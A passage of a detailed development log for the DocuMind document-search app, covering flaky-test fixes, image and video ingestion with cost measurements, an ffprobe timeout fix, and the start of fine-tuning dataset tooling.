  and the test expects exactly two to be ready. It waits 0.5 seconds and assumes that all ten have
  asked by then. This time, one write to the disk took about 0.3 seconds. Five were refused at once,
  but three asked later, when the first two had already returned what they had reserved and not
  used. Two of those three really fit into the budget, so four were ready. The limit was never
  exceeded: the test checks that first, and this check passed. So the test depends on time, the app
  is right. The next entry describes the fix.

## 2026-12-17 — Phase 5.2c: Budget tests without a fixed waiting time

**Built:** The one backend test that failed in the last full run no longer depends on the speed of
the computer. A similar test for chat had the same weakness and is fixed too. Only tests changed,
not the app and not the database settings.

**Files (in `backend/tests/integration`):**
- `test_ingestion.py`: `test_documents_compete_for_the_budget_of_one_user`
- `test_chat.py`: `test_questions_at_the_same_moment_share_one_budget`

**How it works:**
1. Ten documents of one user and one of another start at once. The fake OpenAI does not answer yet.
2. So each document can only do one of two things: wait at OpenAI, or be refused and end. Both give
   one signal (`arrived`, a semaphore).
3. The test waits for eleven signals. Then everybody has asked for budget, and it checks: three
   requests, eight refused, and exactly two reservations of this user.
4. Only now OpenAI answers. All checks from before are still there, and "eight refused" is new.
5. The chat test works the same way: one question already waits at OpenAI, four more ask, and the
   test waits for four signals. One of them fits, and three are refused.

**Key concepts:**
- **Flaky test:** it passes or fails with the same code. Usually it assumes that something is
  finished after some time, instead of waiting for it.
- **Semaphore as a counter of signals:** `release()` adds one, `acquire()` waits for one and takes
  it. A signal that comes early is not lost.
- **Reservation:** before a call we book its highest possible cost, and afterwards the real cost
  replaces it. So budget comes back, and someone who asks later may fit.

**Decisions:** Wait for events. Rejected: a longer `sleep`. It makes every run slower, and an even
slower disk breaks it again. Also rejected: allowing more than two ready documents, because then
the test would no longer notice some real mistakes.

**Commands:** `cd backend`, then
`uv run pytest -m integration tests/integration/test_ingestion.py -k compete_for_the_budget` and
`uv run pytest -m integration tests/integration/test_chat.py -k same_moment`

**Verified:** No paid calls. For the documents, temporary code outside of the repository forced both
situations:

| Situation | Old test | New test |
|---|---|---|
| Three documents ask 3 seconds late | failed in 2 of 2 runs, 3 ready instead of 2 | 3 of 3 variants passed |
| The lock of `CostGuard` is switched off | not tried | 3 of 3 variants failed, 11 requests instead of 3 |

- The first row shows that time was the cause. The second row shows that the test still finds a
  real mistake, and that the lock is what protects the budget.
- Without the temporary code, the three variants passed in three runs, and then 13 of 13 tests about
  budgets and simultaneous work. The full suite was not repeated, so its last result is still 1,037
  passed, 2 skipped and 1 failed. The failed test is the one fixed here.
- Chat: with one question 3 seconds late, the old test failed and the new one passed in 2 of 2 runs.
  Without the delay it passed in three runs, and then 3 of 3 tests about simultaneous chats.

**Interview Q&A:**
1. *A test fails only sometimes. What do you do?* I do not just run it again. I look for the
   assumption about time, force the bad order on purpose, and fix the test only when I can make it
   fail whenever I want.
2. *How did you know that the test was wrong and not the budget check?* The check for the limit came
   first and passed. The numbers also fit: limit 7, a reservation is 3, the real cost is 1. After
   two answers, 1 + 1 + 3 = 5 is allowed, so a late document may start.
3. *Why does the lock matter?* Reading the sum and adding a reservation are two steps. Without the
   lock, all read the same old sum, and all believe that they fit.

**Gotchas:**
- **One flaky test is often not alone.** After the first fix, I searched for other fixed waiting times
  in tests about the budget and found the chat test, which waited 0.3 seconds. It had passed
  in the last full run, but failed when I made one question 3 seconds late.

## 2026-12-17 — Phase 6.1: Images

**Built:** You can upload PNG and JPG files and ask questions about them. The AI model describes each
image and copies its text, and this becomes one passage in the search. If an answer cites the image,
the source card shows a preview. PDFs work exactly as before.

**Files:**
- New in `backend/src/app`: `ingestion/program.py`, `ingestion/convert_image.py`,
  `ingestion/image.py`, `services/image_description.py`, `repositories/media_text.py`
- New migration: `20261217_1500_create_media_texts.py`. New dependency in `pyproject.toml`: Pillow.
  LlamaIndex had already installed it, but we should not rely on that.
- Changed: `services/ingestion.py`, `services/documents.py`, `services/llm.py`, `services/chat.py`,
  `services/retrieval.py`, `llm/base.py`, `llm/pricing.py`, `llm/prompts.py`,
  `llm/openai_provider.py`, `vectorstore/chroma.py`, `repositories/chunk.py`,
  `repositories/document.py`, `models/document.py`, `schemas/chat.py`, `storage/base.py`,
  `ingestion/pdf.py`, `ingestion/extract.py`, `ingestion/limits.py`, `api/v1/documents.py`,
  `worker.py`, `docs/data-lifecycle.md`
- Frontend: new `features/documents/Thumbnail.tsx`. Changed: the source card, the upload checks, and
  all texts that named only PDFs
- Tests: new `test_image.py` and `integration/test_images.py`, and additions to existing files

**How it works:**
1. A separate program opens the upload with Pillow, the same way as for PDFs: limited time and memory,
   none of our secrets, no files written. It turns the image as the camera says, shrinks it to at
   most 1536 pixels, puts it on a white background and draws it into a **new** JPEG. It also makes a
   preview of 480 pixels.
2. The preview is saved next to the original, under `<storage key>-thumbnail`.
3. `ImageDescriber` looks into the table `media_texts` first. If an earlier attempt has already paid
   for this description, it is used again.
4. Otherwise it checks the budget, reserves the highest possible cost, and sends the copy to
   `gpt-6-luna` with the prompt `describe_image@1`. The answer is saved at once.
5. From here on, the image is a document with one chunk, and takes the same way as a PDF: embedding,
   ChromaDB, comparison, "ready".
6. `GET /documents/{id}/thumbnail` gives the preview only to the owner. Everybody else gets the same
   404 as for a document that does not exist.

**Key concepts:**
- **Describing images as text:** our search compares texts. So we turn the image into text once, and
  search, citations and chat need no change. The price: what the description leaves out cannot be
  found.
- **Decompression bomb:** a file of a few kilobytes that unpacks to gigabytes. We read the size from
  the first bytes of the file, and refuse more than 64 million pixels before unpacking anything.
- **Metadata (EXIF):** a photo often contains the GPS position and the camera. Our copy is a new image,
  so nothing of this reaches OpenAI or the browser. The uploaded original stays as it was.
- **Image tokens:** OpenAI covers an image with squares of 32 × 32 pixels and charges tokens for each.
  So the size in pixels decides the price, not the size of the file.
- **Blob URL:** an `<img>` cannot send our login. So our code loads the file with the login and gives
  the image a temporary address, which exists only in this browser tab.

**Decisions:**
- **The original is never sent or shown.** Rejected: passing the upload on. Hidden data would leave
  with it, and a file that is an image and something else at the same time would reach the browser.
- **Descriptions are saved under image + model + prompt version.** Rejected: one column in
  `documents`. With a new prompt version, we could not tell which text belongs to it. Table and
  columns are general, so Phase 6.2 can use them for video frames.
- **Reservation with a factor of 2.5 tokens per square.** Rejected: 1.2, the factor of the other
  current models. See "Uncertain costs".
- **A refusal is not saved.** The prompt asks for an answer that starts with "Description:". Without
  it, the document fails. Otherwise "Sorry, I can't help with that" could be cited as a fact.
- **The preview is loaded with the login.** Rejected: an address with a secret in it. Addresses end up
  in browser histories and logs.
- **Left out on purpose:** start and end seconds in the sources. They come with videos in 6.2, and can
  be added then without changing saved answers.

**Uncertain costs (read this before using real images):**
- **The factor for images of `gpt-6-luna` is not published.** OpenAI's table (checked on 2026-12-17)
  lists 1.2 for all current models in it, and 2.46 as the highest for any. We reserve 2.5. What
  we record in the end is the real number from OpenAI's answer. If it is ever above our reservation,
  the log says `llm_tokens_underestimated`. No real call has been made yet, so this is still an
  assumption.
- Estimate for an image of 1536 × 1152 with factor 1.2 and 400 tokens of answer: about $0.0004.
  Reserved for a moment: $0.0035, because three attempts with 1,000 tokens each are possible. So
  the limit of $0.025 would be enough for about 50 such images per day, if the factor is right.
- **An attempt that gets no answer may still be charged.** Then its highest cost stays in
  `usage_logs`, marked with `is_estimate`. We rather count too much than too little.

**What happens after a crash:**

| The worker stops... | Paid again? |
|---|---|
| before the request to OpenAI | No, nothing was bought |
| while OpenAI works, or before we could save the answer | **Yes, each time this happens** |
| after the description was saved | No |
| after the embedding was saved in ChromaDB | No |

The second row cannot be closed completely: OpenAI and our database cannot share one transaction. A
document gets three attempts if the worker crashes. A normal restart does not count as an attempt, so
there only the daily limit stops repeated costs: each lost request stays in it with its full
reservation.

The document of a crashed worker is taken over after about six minutes. Until then it says
"Processing". The lock of arq in Redis ends a little earlier, after 340 seconds.

**Known limits:**
- Very long screenshots become narrow when they are shrunk to 1536 pixels, and small text in them
  can become unreadable. Upload them in parts.
- The description is written by an AI model and can be wrong, above all for numbers in charts.
  The answer cites the image, so check it there.
- If some pixels are missing inside of a file that is otherwise correct, Pillow fills them with black
  and gives no error. A file that is cut off is refused.
- Only the first image of an animated PNG is used. HEIC, WebP and GIF are refused.
- The daily limit, retries and the limit for uploads are the same as for PDFs. There is no separate
  limit for images.

**Commands:**
- Order after an update: `make migrate`, then `docker compose up -d --build`. The old code works with
  the new table, so this order is safe.
- Tests: `uv run pytest tests/test_image.py`, and with the Docker stack
  `uv run pytest -m integration tests/integration/test_images.py`
- Go back: `uv run alembic downgrade e2b7d40c9a16` deletes the saved descriptions. Images that are
  ready stay usable, because ChromaDB has their text.

**Verified:**
- Only targeted tests, with a fake OpenAI: 25 for the image program, 13 for the whole way of an image
  with the real PostgreSQL and ChromaDB, 139 in the integration files that I changed, and 16 for the
  chat. All passed. ruff and mypy are clean. The full backend suite was not run.
- Frontend: 102 unit tests and 38 checks in Chrome passed. ESLint and the build are clean.
- For the same PDF question, the request to OpenAI is the same byte for byte as on `main`. The
  details saved in ChromaDB for a PDF are the same, too.
- In a separate copy with the real API and worker, the worker was killed right after the
  description had been saved. After the restart the document became ready, and the fake OpenAI had
  got only one request for the image. I did this twice, once with the normal waiting time.
- In the Linux container with the limit of 1 GB: PNG files with 64 million pixels and photos with 50
  million take between 0.5 and 1.4 seconds.
- The migration ran on the development database after a backup. All rows, files and vectors are the
  same as before. **No paid calls, so the quality of real descriptions is not tested yet.**

**Interview Q&A:**
1. *How do you make images searchable in a RAG system?* Two ways: embed the image itself with a
   multimodal model, or describe it as text. I describe it. Then one index and one prompt work for
   everything, and the text of signs and screenshots can be found. The risk is that details get lost.
2. *How do you avoid paying twice if the worker crashes?* Every paid result is saved immediately, under
   a key of what was asked: hash of the image, model and prompt version. A new attempt looks there
   first. Only the moment between OpenAI's answer and our commit remains, and I say so openly.
3. *What is dangerous about an uploaded image?* It can unpack to gigabytes, attack the library that
   reads it, contain private data, or pretend to be another type. So a limited separate program
   reads it, and only a newly drawn copy goes on. Text in the image can also contain commands for the model: the
   prompt treats it as data.

**Gotchas:**
- **Large transparent PNGs took more than 30 seconds under Linux.** Shrinking transparent pixels needs
  several copies of the image in memory, close to our limit. Now the image is first put on white and
  then shrunk: 1.3 seconds. On Windows there is no memory limit, so only the test in the container
  showed it.
- **One check in Chrome failed once:** the window for choosing files did not open within 30 seconds. It
  passed in 16 repetitions, 8 of them with the old code, and in the next full run. I do not know
  the cause. The computer was very busy at that time.
- **Grey images with 16 bits became almost white.** Pillow cuts off everything above 255 instead of
  scaling. We divide by 256 first.
- **A JPEG comment survives a conversion.** Pillow copies it into the new file. Only a completely new
  image is clean. A test hides words in EXIF, GPS and comments and looks for them afterwards.
- **`gpt-4o-mini` counts images differently:** 2,833 tokens plus 5,667 per square of 512 pixels. An
  image costs up to $0.004 there, about ten times as much as our estimate for Luna. So each model
  has its own rule in `pricing.py`.

## 2026-12-17 — Phase 6.1: First real image, measured costs

**Built:** Nothing new in the code. I uploaded the cafeteria sign with the real `gpt-6-luna` and asked
one question about it. This entry compares the recorded costs with our calculation. It replaces two
statements in the entry above: "no real call has been made yet" and "the quality of real descriptions
is not tested yet".

**Files:** `NOTES.md`

**Measured:** (image sent: 1536 × 1024 pixels)

| Operation | Input tokens | Output tokens | Booked cost | `is_estimate` |
|---|---|---|---|---|
| `image_description` | 2,105 | 78 | $0.00030205 | false |
| `embedding` of the description | 172 | 0 | $0.00000344 | **true** |
| `question_embedding` | 24 | 0 | $0.00000048 | **true** |
| `chat` | 1,506 | 23 | $0.00019968 | false |
| Together | | | **$0.00050565** | |

The description contains all the text of the sign without a mistake. The answer was correct (Friday,
11:30 to 13:30) and cited the image. This is one simple image with large text, so it says little about
photos, charts or small text.

**How it works:**
1. *Image cost.* 2,105 × $0.10 + 78 × $0.50 per million would be only $0.0002495. The rest is the price
   for writing to OpenAI's cache: $0.125 instead of $0.10. `usage_logs` does not store how many tokens
   were written, but only one number fits the recorded cost: 2,102. So 3 × $0.10 + 2,102 × $0.125 +
   78 × $0.50 = $0.00030205 (per million tokens). The calculation is correct.
2. *Estimate flags.* Both embeddings are marked correctly. The log shows attempts that got no answer
   within 30 seconds: one for the description, two for the question. OpenAI may have charged them, and
   we cannot find out. So we book each of them with its full price:
   - description: 86 tokens × 2 attempts = 172 tokens
   - question: 8 tokens × 3 attempts = 24 tokens
3. If OpenAI did not charge the lost attempts, the real total is $0.00050361. The difference is
   $0.00000204. The chat answer shows "≈" because the cost of its question is partly an estimate.

**Key concepts:**
- **`is_estimate`** does not mean that the price is guessed. It means that at least one attempt ended
  without an answer, so the booked cost is an upper limit.
- **Factor for images:** tokens per square of 32 × 32 pixels. This image has 48 × 32 = 1,536 squares.

**Decisions:**
- **The reservation stays at factor 2.5.** Rejected: lowering it to 1.2 now. One measurement is not a
  published price. We reserved $0.00335 for this image and gave back all but $0.00030, so the high
  factor costs nothing. It only matters when the daily budget is nearly used up.

**What is still uncertain about prices for images:**
- The factor is **about 1.2**, but this is calculated, not published. OpenAI reports only one number for
  text and image together. The prompt has 252 tokens, and OpenAI adds a few more that we cannot
  count. With 0 to 40 of them, the factor is between 1.18 and 1.21. Even if all 2,105 tokens
  were for the image, it would be 1.37, far below 2.5.
- Measured with one image of one size. Other sizes should follow the same rule, but this is not tested.
- OpenAI can change the factor or the price. Then the log says `llm_tokens_underestimated`, but only if
  the tokens are above our reservation. A new price per token would not be noticed at all.
- These are our own calculations from the tokens that OpenAI reported. I have not compared them with
  the bill of OpenAI.

**Commands:** show the latest costs (free):
`docker exec documind-postgres-1 psql -U documind -d documind -c "select operation, input_tokens, output_tokens, cost_usd, is_estimate from usage_logs order by created_at desc limit 4"`

**Verified:** recalculated with the functions of `pricing.py`, and compared with the database and the
logs. The existing tests for prices, estimate flags and the cost guard pass, with a fake OpenAI. No
additional paid calls.

**Interview Q&A:**
1. *Your provider does not publish a price. How do you stay within a budget?* I reserve with a factor
   above every published one, and then record the tokens from the answer. A log message warns
   me if the reservation was ever too low. After the first real call, I compared both.
2. *A request timed out. What did it cost?* Nobody knows: the provider may have finished it. I book the
   highest possible cost and mark the row. So a user can never spend more than the limit, and reports
   can separate measured costs from estimates.
3. *Why was the cost higher than tokens times price?* Writing to the prompt cache costs 25% more for
   this model. If you forget it, your numbers are too low.

**Gotchas:**
- **Three of five embedding requests timed out** (30 seconds each). The question waited 64 seconds
  before the answer could start. The logs do not show whether OpenAI or the network was slow. The
  retries worked as planned, and nothing was lost.

## 2026-12-17 — Phase 6.2: Video transcription, frames and timestamp citations

**Built:** You can upload an MP4 video of up to 3 minutes. DocuMind writes down what is said and what
the pictures show, and finds both in a search. An answer cites the moment, for example "demo.mp4,
0:30–1:00", and the source card plays the video from there.

**Files:**
- New backend: `ingestion/convert_video.py`, `ingestion/video.py`, `llm/openai_transcription.py`,
  `services/transcription.py`, `services/media_texts.py`, `services/video_description.py`, migration
  `20261217_1800_add_audio_seconds.py`
- Changed backend: `ingestion/limits.py`, `ingestion/program.py`, `llm/` (base, pricing, prompts, provider,
  tracing), `services/` (chat, cost_guard, documents, file_validation, image_description, ingestion, llm,
  retrieval), `repositories/`, `models/`, `schemas/chat.py`, `vectorstore/chroma.py`, `worker.py`,
  `api/v1/documents.py`, `core/config.py`
- Frontend: new `VideoPlayer.tsx`; changed source cards, upload checks, types and texts
- Tests: new `test_video.py`, `test_transcription.py`, `test_videos.py`, `test_video_program.py`,
  `e2e/film.mp4` (a test video with 28 KB), and changes in the existing ones
- `CLAUDE.md` (cost rule: `gpt-transcribe` is allowed), `docs/data-lifecycle.md`

**How it works:**
1. **Split, for free.** A separate program starts ffmpeg. It takes the sound and one picture every 5
   seconds. It has no API key, and limits for time, memory and output. It stops after 3 minutes of real
   content, because the length written in a file can be false.
2. **Parts of about 30 seconds.** The cut moves by up to 2 seconds to the quietest place, so that it
   rarely hits a word. Silent parts are not sent to OpenAI.
3. **Skip equal pictures.** A slide that stays for 30 seconds is sent once, not six times.
4. **Check the budget for the whole video** before the first paid call.
5. **Buy the texts one after the other:** first the speech of each part, then one description of its
   pictures. Each text is saved at once in `media_texts`.
6. **One passage per part:** speech and description together, with start and end in seconds. It goes
   into PostgreSQL and ChromaDB like the passage of a PDF.
7. **Play.** The website loads the video with the normal login, only after a click, and jumps to the
   cited second.

**Key concepts:**
- **Transcription:** turning speech into text. `gpt-transcribe` costs $0.0045 per minute and returns no
  times. Because we cut the sound ourselves, we know the time of each part anyway.
- **Frame deduplication:** compare small grey versions of two pictures (64 × 64 fields). If no field
  differs by more than 16 of 255, the second picture is skipped.
- **Time-based chunks:** a PDF passage has a page, a video passage has `start_seconds` and `end_seconds`.
  Old citations without these fields can still be read.
- **Expected and reserved cost:** expected is what a call probably costs. Reserved is the most it can
  cost, with all retries. `calculate_budget()` adds the expected costs of the earlier calls to the
  reservation of the next one, and takes the highest sum.

**Decisions:**
- **Own comparison of pictures instead of a perceptual hash.** The plan named a hash. In my test it
  treated the slides "140 euros" and "160 euros" as equal, because it only keeps coarse shapes. Comparing
  the small pictures field by field finds a changed digit and still ignores compression noise.
- **One chunk for speech and pictures.** Rejected: separate chunks. A question often needs both ("what
  does she say about this slide?"), and two chunks per moment would fill the five search results.
- **Estimates use the measured factor, reservations do not.** From the first real image (about 1.2
  tokens per square) I set 1.25 for estimates. Reservations stay at 2.5, because one measurement is not
  a published price. Without the estimate, a 3-minute video would never fit into $0.025.
- **The website loads the whole file before playing.** Rejected: streaming with a token in the address.
  Addresses end up in logs and browser history. With 20 MB at most, loading is acceptable.
- **An unusable description of one part does not stop the video.** It is saved as "none" and not bought
  again. If nothing at all is usable, the document fails with a clear message.

**Costs (calculated from list prices, no real call yet):**

| Video | Expected | Must be free in the daily budget |
|---|---|---|
| 1 minute | $0.005 to $0.006 | about $0.009 |
| 3 minutes | $0.015 to $0.017 | $0.018 to $0.020 |

So with $0.025 per day, only one long video fits. If the budget is too small, nothing is bought.

**Uncertain costs:**
- OpenAI returns the seconds it charges, and we book them. How it rounds them is not documented for
  us, so we reserve one second more per attempt.
- After a lost answer nobody knows if it was charged. We book the full price and set `is_estimate`.
- The image factor comes from one image. Several small pictures in one request are not measured yet.

**What happens after a crash:**
- Every saved text is reused. Only the call that was running can be paid twice: if the worker dies after
  OpenAI has answered and before our commit, this one text is bought again.
- Its reservation stays in `usage_logs` with `is_estimate = true`. This is on the safe side: the user's
  budget for this day is then too small, never too large.
- A worker that has lost its claim stops before the next paid call.

**Known limits:**
- A citation points to a part of about 30 seconds, not to the exact sentence.
- Something visible for less than 5 seconds can be missed.
- Some phones save videos as HEVC. We can read them, but not every browser can play them.
- The quality of `gpt-transcribe` and of the descriptions of video pictures is not tested with real calls.

**Commands:**
- Tests: `cd backend && uv run pytest` and `uv run pytest -m integration` (needs Docker and ffmpeg)
- Frontend: `cd frontend && npm test` and `npm run test:e2e`
- Update your own installation: `cd backend && uv run alembic upgrade head`, then
  `docker compose up -d --build --wait api worker frontend`

**Verified:**
- Backend: 881 unit tests passed, 2 skipped. ruff and mypy are clean.
- The full integration suite ran once: 271 passed, 1 failed. The failed test still expected that videos
  are left alone, which was the rule before this phase. I replaced that half with a new test: a false
  video is refused for free. Then the 70 tests of this file passed. I did not repeat the full suite.
- Frontend: 104 unit tests and 40 checks in Chrome passed. ESLint and the build are clean.
- In a separate copy with the real API, worker and Chrome, and a fake OpenAI, the worker was killed
  while a description was being bought. Both transcripts were reused after the restart, and only the
  interrupted description was asked for again. The player started at the cited second. Another user got
  404, and nobody without a login got the video (401).
- In the Linux container with 1 GB: a 3-minute video with 1080p takes 7.6 seconds to split, with 4K 27.6.
- The migration ran on the development database after a backup. All rows, files and vectors are the same
  as before.
- **No paid calls.**

**Interview Q&A:**
1. *How do you make a video searchable?* I cut it into parts of about 30 seconds. One model writes down
   the speech, another describes the pictures that differ. Both texts become one chunk with start and end
   time. So the existing search, prompt and citations work, and the answer can jump to the moment.
2. *A job makes 12 paid calls and crashes after the seventh. What happens?* Every result is saved right
   after its call, under a key of input hash, model and prompt version. The next attempt finds seven
   texts and buys five. My test does this with four texts: it stops after
   each one and counts the requests.
3. *How do you keep an unknown video from costing too much?* I measure the real content instead of
   trusting the stated length, skip silence and equal pictures, and check the budget for the whole file
   before the first call. Each call also reserves its highest possible price.

**Gotchas:**
- **ffmpeg failed in the Linux container, but not on Windows.** It starts threads for each of 16 cores, and
  their memory went over the limit of 1 GB. Fixed numbers of threads solved it.
- **ffmpeg starts as a child of our program.** Stopping only our program would leave it running. We now stop
  the whole process group. In the container nothing was left after a cancelled job.
- **Sound that starts later than the picture** moved all words to a wrong time. ffmpeg now fills the gap
  with silence.
- **The API was reported as unhealthy after the rebuild.** There was no error. The first start reads all
  libraries from a slow disk and took longer than the health check waits. It was healthy shortly after.
- **A failed suite looked successful:** I ran `pytest; echo`, so the shell returned the result of `echo`.
  Read the last lines of pytest, not only the exit code.
- **A file that was cut off in the middle was accepted,** and only its first part was searchable. Now we
  compare the real with the stated length and refuse it.

## 2026-12-17 — Phase 6.2: First real video, measured costs

**Built:** Nothing new in the code. I uploaded `onboarding.mp4` (62 seconds, two slides, a computer voice)
with the real models and asked one question about it. This entry replaces two statements of the entry
above: "no real call yet" and "the quality is not tested with real calls".

**Files:** `NOTES.md`

**Measured:**

| Operation | Usage | Booked cost | `is_estimate` |
|---|---|---|---|
| `transcription`, part 1 (30.8 s) | 31 seconds | $0.00232500 | false |
| `transcription`, part 2 (31.3 s) | 32 seconds | $0.00240000 | false |
| `video_description`, part 1 (2 pictures) | 1,133 input, 117 output tokens | $0.00020005 | false |
| `video_description`, part 2 (1 picture) | 725 input, 73 output tokens | $0.00010900 | false |
| `embedding` of both passages | 349 tokens | $0.00000698 | false |
| `question_embedding` | 9 tokens | $0.00000018 | false |
| `chat` | 870 input, 17 output tokens | $0.00009550 | false |
| Together | **63 seconds of sound** | **$0.00513671** | |

Processing the video cost $0.00504103, and the question $0.00009568. Transcription is 92% of the total.

**How it works:**
1. *Why 63 seconds for a video of 62.1?* We send two sounds, and the recorded seconds are whole numbers:
   30.8 became 31, and 31.3 became 32. So each request seems to be rounded **up**. 63 / 60 × $0.0045 =
   $0.004725. Our reservation covers this, because it counts one second more than the rounded length.
2. *Was the estimate good?* Before the first call, the log said `expected_usd` 0.00532775 for the four
   texts. They cost $0.00503405, which is 5.5% less. The check asked for $0.009735 of free budget.
3. *Factor for pictures.* Each picture has 768 × 432 pixels, so 24 × 14 = 336 squares. The two requests
   use the same prompt and differ by one picture: 1,133 - 725 = 408 tokens, about 5 of them for the
   longer list of times. (408 - 5) / 336 = **1.20 tokens per square**. This confirms the 1.18 to 1.21 from
   the first image, and here the unknown size of the prompt cancels out.
4. *Writing to the cache.* Only the first description paid for it: 1,130 tokens at $0.125 fit the booked
   cost exactly. The other two requests were below 1,024 tokens and fit the normal price.

**Quality:** Both transcripts have the same words as the text I had given to the computer voice. Numbers
are written as digits ("140 euros"). The descriptions contain all the text of both slides. The answer was
correct and cited 0:30 to 1:02. This is an easy video: one clear voice, no noise, large text.

**Key concepts:**
- **Comparing two requests** that differ in only one thing is a simple way to measure a price that nobody
  publishes. Everything that is equal in both disappears in the subtraction.

**Decisions:**
- **Estimate factor 1.25 and reservation factor 2.5 stay.** Two measurements agree on 1.20, but they are
  still not a published price. Rejected: lowering the reservation now. Most of the price of a video is
  speech, so it would hardly help.

**Remaining limitations of images and videos:**
- **A healthy video was refused once.** The first upload got 422 "The video is damaged or cannot be read".
  The log shows `TimeoutExpired`: `ffprobe` did not answer within 10 seconds. The second upload, 22
  seconds later, worked. Probably the program was loaded from the slow disk for the first time, but I have
  not proved that. No money was lost. **Not fixed yet:** the message is wrong for a timeout. It should say
  "try again", and the limit could be longer.
- **Rounding up is seen in two requests, not documented.** Estimates do not round up, so they are up to one
  second per part too low. For 3 minutes that is at most $0.00045.
- **Not tested with real calls:** real voices, accents, noise, music, several speakers, other languages,
  photos, charts, small text, and a video of 3 minutes.
- **Precision:** a citation points to a part of about 30 seconds. Something visible for less than 5
  seconds can be missed. The answer cannot say who is speaking.
- **Budget:** $0.025 per day is enough for one video of 3 minutes, not for two.
- **Playback:** the whole file is loaded first, and HEVC does not play in every browser.
- **Crash:** the one call that was running can be paid twice.
- These are our own calculations from the usage that OpenAI reported. I have not compared them with the bill.

**Commands:** show the costs (free):
`docker exec documind-postgres-1 psql -U documind -d documind -c "select operation, audio_seconds, input_tokens, output_tokens, cost_usd, is_estimate from usage_logs order by created_at desc limit 7"`

**Verified:** the seven rows and their sum in the database, the plan and the timeout in the logs, and the
saved texts against the text of the voice. All `is_estimate = false` are correct: no call had an attempt
without an answer. No additional paid calls, no change of code, and so no new test run.

**Interview Q&A:**
1. *What does one minute of video cost in your system?* About half a cent. Transcription is over 90% of
   it, because it is paid per minute, while only pictures that differ are sent to the vision model.
2. *Why is the recorded length longer than the video?* Each part is a request of its own and was rounded up
   to a full second. More parts mean more rounding, which is one reason against very short parts.
3. *How did you check an image price that is not published?* I subtracted two requests that differ by one
   picture. The result, 1.20 tokens per square, agrees with an earlier measurement with another size.

**Gotchas:**
- **A timeout looked like a damaged file.** The user sees the same message for both. Only `error_type` in
  the log told the difference. A check that ran out of time has not proved anything about the file.

## 2026-12-17 — Phase 6.2: Fix for healthy videos that were refused

**Built:** If checking an uploaded video takes too long, DocuMind no longer says that the file is damaged.
It asks the user to upload it again. The check also has more time: 30 seconds instead of 10. This
replaces the point "A healthy video was refused once" in the limitations above.

**Files:** `services/file_validation.py`, `test_file_validation.py`, `integration/test_documents.py`, `NOTES.md`

**How it works:**
1. `ffprobe` reads the length and the tracks of the video. It usually needs well under a second.
2. After 30 seconds, `subprocess.run()` kills it, waits for its end, and raises `TimeoutExpired`.
3. We turn that into our own error: status 503, code `video_check_timeout`, and the message "Checking the
   video took too long. This does not mean that it is damaged. Please upload it again."
4. Nothing is kept: no row, no file, no job. So the next upload starts from the beginning.

| What happened | Status | Code |
|---|---|---|
| `ffprobe` did not finish in time | 503 | `video_check_timeout` |
| `ffprobe` cannot read the file, no video in it, or too long | 422 | `invalid_video` |

**Key concepts:**
- **4xx or 5xx:** 4xx means "your request is wrong, change it". 5xx means "the problem is on our side". A
  timeout proves nothing about the file, so it must be 5xx.
- **Killing and waiting:** a killed program stays in the list of processes until its parent has asked for its
  result. `subprocess.run()` does both, so no extra code was needed, only a test that proves it.

**Decisions:**
- **The user uploads again.** Rejected: trying again by ourselves. A video that makes `ffprobe` hang on
  purpose would then block a thread for 60 seconds instead of 30.
- Size, length, allowed formats and the protection of `ffprobe` (no network, no secrets) are unchanged.

**Commands:** `cd backend && uv run pytest tests/test_file_validation.py` and
`uv run pytest -m integration tests/integration/test_video_check.py tests/integration/test_documents.py`

**Verified:** 60 unit tests and 44 integration tests of the changed parts passed, ruff and mypy are clean.
One test starts a real program that hangs, and checks that it has ended. In the Linux container, the real
`ffprobe` waited for a file that never sends data: after 30 seconds came the new error, and no
`ffprobe` was left. No paid calls. The other tests were not run again.

**Interview Q&A:**
1. *Why 503 and not 422 for a timeout?* 422 blames the file, and the user would convert a healthy video for
   nothing. 503 says that we could not finish, and that trying again can help.
2. *Why have a timeout at all?* The file comes from a stranger. Without a limit, a few prepared videos could
   hold all threads of the API forever.

**Gotchas:**
- **`TimeoutExpired` is a kind of `SubprocessError`.** The old code caught only the general one, so both
  cases looked the same. The special error must be caught first.
- **An old test had fixed the wrong behaviour:** it listed the timeout among the damaged files. A test shows
  that the code does what we wrote down, not that what we wrote down is right.
- The cause of the slow check is still not proved. Probably `ffprobe` was loaded from a slow disk for the
  first time. If it takes even longer than 30 seconds, the user now at least sees the right message.

## 2026-12-17 — Phase 7.1: Tools for the fine-tuning dataset

**Built:** Everything that turns public US government documents into training examples for a small model:
the list of sources, a Colab notebook in which a free model writes the questions and answers, and a program
that checks them and writes the splits. **The dataset itself does not exist yet.** It needs one run of the
notebook on Colab, so 7.1 is not ticked in the progress list.

**Files:** new: `finetune/make_dataset.py`, `finetune/teacher.py`, `finetune/sources.json`,
`finetune/generate_colab.ipynb`, `backend/tests/test_make_dataset.py`. Changed: `finetune/README.md`, and the
paths for lint, types and tests in `Makefile` and `backend/pyproject.toml`. No file of the app was changed.

**How it works:**
1. `prepare` checks the checksum of each PDF and cuts it with the chunker of the app. It keeps only useful
   pages and adds five similar but wrong passages to each passage. The result is `colab_input.zip`.
2. The notebook loads Qwen2.5-7B-Instruct on a free GPU. The teacher writes questions with an answer and an
   exact quote, checks its own answers, and joins two questions into one. Each reply is saved at once.
3. `build` repeats the same steps with the saved replies. It refuses bad examples, picks the right number of
   each type, and writes `train.jsonl`, `validation.jsonl`, `test.jsonl`, `manifest.json` and `review.md`.
4. A person reads `review.md`: all 40 test examples and 40 of the training examples.

| Split | Examples | Documents | Usable passages |
|---|---|---|---|
| Training | 270 | 4 from OSHA, 2 from NIST | 194 |
| Validation | 30 | 1 from DOE | 53 |
| Test | 40 | 1 from the IRS | 52 |

NIST SP 800-61r3 replaced the CPSC handbook. Page 3 says that it is "not subject to copyright in the United
States". It gives 48 of the 194 training passages. Title pages, references and the change log are left out.

**What is checked:**
- **The answer is supported:** the quote must be in the passage, every number of the answer must be in the
  quote, no "not" may be lost or added, and most words must come from the quote.
- **The citation is right:** exactly one passage contains the quote, and the answer cites that one. The
  `CitationFilter` of the app must show the whole answer.
- **`NO_ANSWER` is right:** the correct passage is removed, its quote is nowhere else, and the teacher found no
  answer in the other five.
- **No duplicates:** each fact and quote is used once, a passage gives at most two answers, and similar
  questions are refused, also between the splits.
- **No leaks:** 8 equal words in a row between two splits or with the Phase 4 evals are not allowed.
- **Same prompt, right length:** `build_messages()` of the app makes the messages. The complete example with
  answer and chat format may have at most 4,096 tokens. Longer ones are dropped, never cut.

**Key concepts:**
